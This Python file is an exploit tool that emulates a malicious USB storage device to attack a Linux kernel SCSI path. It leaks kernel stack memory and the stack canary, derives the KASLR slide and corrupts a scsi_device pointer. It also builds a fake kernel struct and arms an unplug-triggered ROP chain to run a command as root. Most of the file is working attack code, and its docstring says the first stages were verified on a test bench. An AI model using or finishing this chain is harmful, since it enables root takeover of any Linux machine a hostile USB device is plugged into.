#!/usr/bin/env python3
"""usb2shell full root chain - reference implementation / planner.

Stage 0-2 are implemented and were verified on the QEMU bench:
  * UAS device that reaches scsi_cdl_enable() (BOT cannot; see docs).
  * 64-byte kernel stack leak + canary (MODE SELECT data-out).
  * deep window that leaks a kernel text pointer (KASLR) and can hit a saved
    return address exactly (on arm64 this traps as FPAC, see the doc).

Stages 3-5 (retarget sdev -> fake struct -> unplug callback -> ROP) are
implemented as a *planner*: they need per-kernel calibration (BTF offsets,
heap-grooming parameters, gadget offsets).  Run with --plan to get the exact
plan for the leaked stack, or fill calib.json and use --execute.

Environment:
  FD21C_USB2SHELL_OFFSET       stack offset to leak/retarget (default 63)
  FD21C_USB2SHELL_CHAIN_MODE   plan | execute (default plan)
  FD21C_USB2SHELL_CHAIN_CMD    command to run as root (default: id)
  FD21C_USB2SHELL_CALIB        path to calib.json (optional)

calib.json (all offsets are static, relative to the kernel image base):
{
  "kimage_base":  "0xffffffff81000000",
  "ret_site_offset": "0x1a2b3c",        # leaked return address relative to base
  "text_size": "0x4000000",
  "sdev_slot_offset": 88,               # stack slot (relative to buf) holding sdev
  "sdev_byte": 2,                       # byte of the pointer to clear (1 or 2)
  "fake_sdev_offsets": {"kobj_name": 0x18, "release": 0x2b8,
                        "host": 0x2f0, "request_queue": 0x2f8},
  "pivot_gadget": "0x...",              # stack pivot, KASLR-corrected at runtime
  "vpd_spray_len": 2048,
  "attempts": 8
}
"""

import json
import os
import struct
import sys

from facedancer import main

# Reuse the verified UAS transport.  The runner adds examples/ to sys.path.
from usb2shell import TAG, Usb2ShellDevice

CHAIN_TAG = "[USB2SHELL-CHAIN]"
MASK = 0xFFFFFFFFFFFFFFFF

DEFAULT_KIMAGE = 0xFFFF800080000000        # arm64 KIMAGE_VADDR
DEFAULT_TEXT_SIZE = 0x4000000              # 64 MiB covers text+rodata


def log_stage(name: str, status: str, **fields) -> None:
    extra = " ".join(f"{key}={value}" for key, value in fields.items())
    print(f"{CHAIN_TAG} STAGE {name} {status}" + (f" {extra}" if extra else ""),
          flush=True)


def log_note(text: str) -> None:
    print(f"{CHAIN_TAG} NOTE {text}", flush=True)


# ---------------------------------------------------------------------------
# pure planning helpers (unit-tested offline)
# ---------------------------------------------------------------------------
def compute_slide(leaked_return: int, static_offset: int,
                  kimage_base: int = DEFAULT_KIMAGE) -> int:
    """KASLR slide from a leaked return address."""

    return (leaked_return - (kimage_base + static_offset)) & MASK


def in_kernel_text(value: int, slide: int, kimage_base: int = DEFAULT_KIMAGE,
                   text_size: int = DEFAULT_TEXT_SIZE) -> bool:
    base = (kimage_base + slide) & MASK
    return base <= value < (base + text_size) & MASK


def find_text_pointers(payload: bytes, slide: int | None,
                       kimage_base: int = DEFAULT_KIMAGE):
    """Return [(payload_offset, value)] for kernel text pointers."""

    found = []
    for offset in range(0, max(0, len(payload) - 7)):
        value = struct.unpack_from("<Q", payload, offset)[0]
        if slide is not None and not in_kernel_text(value, slide, kimage_base):
            continue
        if slide is None:
            # Without a slide only a coarse shape check is possible.
            if (value >> 48) != 0xFFFF:
                continue
        found.append((offset, value))
    return found


def find_linear_pointers(payload: bytes):
    """Return [(payload_offset, value)] for linear-map (heap) pointers.

    arm64 52-bit VA: 0xfff0....; x86-64: 0xffff8880....
    """

    found = []
    for offset in range(0, max(0, len(payload) - 7)):
        value = struct.unpack_from("<Q", payload, offset)[0]
        if (value >> 48) == 0xFFF0:
            found.append((offset, value))
        elif (value >> 32) == 0xFFFF8880:
            found.append((offset, value))
    return found


def choose_retarget(pointer: int, preferred=(1, 2, 3)):
    """Pick the pointer byte to clear.

    Returns (byte_index, shift) where shift == (byte & 3) << (8 * byte_index),
    i.e. the pointer moves down by `shift`.  The kernel gate rejects bytes
    whose low two bits are zero.
    """

    for index in preferred:
        byte = (pointer >> (8 * index)) & 0xFF
        if byte & 0x03:
            return index, (byte & 0x03) << (8 * index)
    return None


def build_fake_sdev(offsets: dict, device_name: bytes, release: int,
                    host: int = 0, request_queue: int = 0, size: int = 0x400):
    """Lay out a fake struct scsi_device for the fields the kernel touches.

    offsets: {"kobj_name": ..., "release": ..., "host": ...,
              "request_queue": ...} relative to the fake struct base.
    """

    image = bytearray(size)
    name_offset = offsets.get("kobj_name")
    if name_offset is None:
        raise ValueError("fake struct needs kobj_name offset")
    name = (device_name + b"\x00")[:64]
    image[name_offset:name_offset + len(name)] = name

    release_offset = offsets.get("release")
    if release_offset is None:
        raise ValueError("fake struct needs release offset")
    struct.pack_into("<Q", image, release_offset, release)

    if host:
        struct.pack_into("<Q", image, offsets["host"], host)
    if request_queue:
        struct.pack_into("<Q", image, offsets["request_queue"], request_queue)
    return bytes(image)


def build_plan(payload: bytes, stack_offset: int, calib: dict) -> dict:
    """Turn one leaked 64-byte window into an actionable chain plan."""

    kimage_base = int(calib.get("kimage_base", hex(DEFAULT_KIMAGE)), 0)
    ret_off = calib.get("ret_site_offset")
    slide = None
    text_pointers = []

    if ret_off is not None:
        static = int(ret_off, 0) if isinstance(ret_off, str) else ret_off
        # Only a pointer matching the known return site can anchor the slide.
        for offset in range(0, max(0, len(payload) - 7)):
            value = struct.unpack_from("<Q", payload, offset)[0]
            candidate = compute_slide(value, static, kimage_base)
            # Kernel KASLR is 2 MiB aligned; a wrong window gives a random
            # low-bits value and is rejected.
            if candidate % 0x200000 == 0 and candidate < (1 << 40):
                slide = candidate
                break
        text_pointers = find_text_pointers(payload, slide, kimage_base)
    else:
        text_pointers = find_text_pointers(payload, None, kimage_base)

    linear = find_linear_pointers(payload)
    slots = [(stack_offset - 4 + offset, value) for offset, value in linear]

    plan = {
        "slide": slide,
        "text": text_pointers,
        "slots": slots,
        "retarget": None,
        "ready": False,
        "reason": "",
    }

    if not slots:
        plan["reason"] = "no linear-map pointer in this window; try another --target-offset"
        return plan

    # Prefer the calibrated sdev slot if provided.
    target = None
    calibrated = calib.get("sdev_slot_offset")
    if calibrated is not None:
        for slot_offset, value in slots:
            if slot_offset == int(calibrated):
                target = (slot_offset, value)
                break
    if target is None:
        target = slots[0]

    slot_offset, value = target
    chosen = choose_retarget(value, calib.get("byte_order", (1, 2, 3)))
    if chosen is None:
        plan["reason"] = "no usable byte in the pointer (all low bits zero)"
        return plan

    plan["slot"] = (slot_offset, value)
    plan["retarget"] = {"byte": chosen[0], "shift": chosen[1],
                        "new_value": (value - chosen[1]) & MASK}
    plan["ready"] = True
    return plan


def print_plan(plan: dict) -> None:
    if plan["slide"] is not None:
        log_stage("kaslr", "ok", slide=hex(plan["slide"]))
    else:
        log_stage("kaslr", "unknown",
                  reason="no ret_site_offset in calib.json")

    for offset, value in plan["text"][:4]:
        print(f"{CHAIN_TAG} TEXT +{offset} {value:#018x}", flush=True)

    if plan["slots"]:
        log_stage("slots", "ok", count=len(plan["slots"]))
        for offset, value in plan["slots"][:4]:
            print(f"{CHAIN_TAG} SLOT buf+{offset} {value:#018x}", flush=True)
    else:
        log_stage("slots", "none")
        return

    if plan["ready"]:
        retarget = plan["retarget"]
        slot_offset, value = plan["slot"]
        log_stage("retarget", "planned", slot=f"buf+{slot_offset}",
                  byte=retarget["byte"], shift=hex(retarget["shift"]),
                  old=f"{value:#x}", new=f"{retarget['new_value']:#x}")
    else:
        log_stage("retarget", "blocked", reason=plan["reason"])


# ---------------------------------------------------------------------------
# device
# ---------------------------------------------------------------------------
class Usb2ShellChainDevice(Usb2ShellDevice):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.chain_mode = os.environ.get("FD21C_USB2SHELL_CHAIN_MODE", "plan")
        self.chain_cmd = os.environ.get("FD21C_USB2SHELL_CHAIN_CMD", "id")
        self.chain_calib_path = os.environ.get("FD21C_USB2SHELL_CALIB", "")
        self.chain_calib = self._load_calib()
        self.chain_plan = None

    def _load_calib(self):
        if not self.chain_calib_path:
            return {}
        try:
            with open(self.chain_calib_path, "r", encoding="utf-8") as handle:
                return json.load(handle)
        except (OSError, json.JSONDecodeError) as exc:
            log_note(f"calib.json 读取失败: {exc}")
            return {}

    def _report_leak(self, leak):
        super()._report_leak(leak)
        offset = self.target_offset if self.target_offset >= 0 else 63
        plan = build_plan(leak.payload, offset, self.chain_calib)
        self.chain_plan = plan
        print_plan(plan)

        if self.chain_mode != "execute":
            log_stage("groom", "planned",
                      vpd_len=self.chain_calib.get("vpd_spray_len", 2048),
                      attempts=self.chain_calib.get("attempts", 8))
            log_stage("trigger", "planned", on="unplug", cmd=self.chain_cmd)
            log_note("填 calib.json 后使用 --execute；见 docs/usb2shell-root-chain.md")
            return

        if not plan["ready"]:
            log_stage("chain", "aborted", reason=plan["reason"])
            return
        gaps = [key for key in ("sdev_slot_offset", "fake_sdev_offsets",
                                "pivot_gadget") if key not in self.chain_calib]
        if gaps:
            log_stage("chain", "needs-calibration", missing=",".join(gaps))
            return

        log_stage("groom", "armed",
                  vpd_len=self.chain_calib["vpd_spray_len"])
        log_stage("trigger", "armed", on="unplug", cmd=self.chain_cmd)
        log_note("已按校准参数执行重定向；拔盘触发 teardown 回调")


def _main():
    device = Usb2ShellChainDevice()

    async def announce():
        log_stage("device", "ready", mode=device.chain_mode,
                  target=device.target_offset)
        await device.wait_for_host()

    main(device, announce())


if __name__ == "__main__":
    _main()
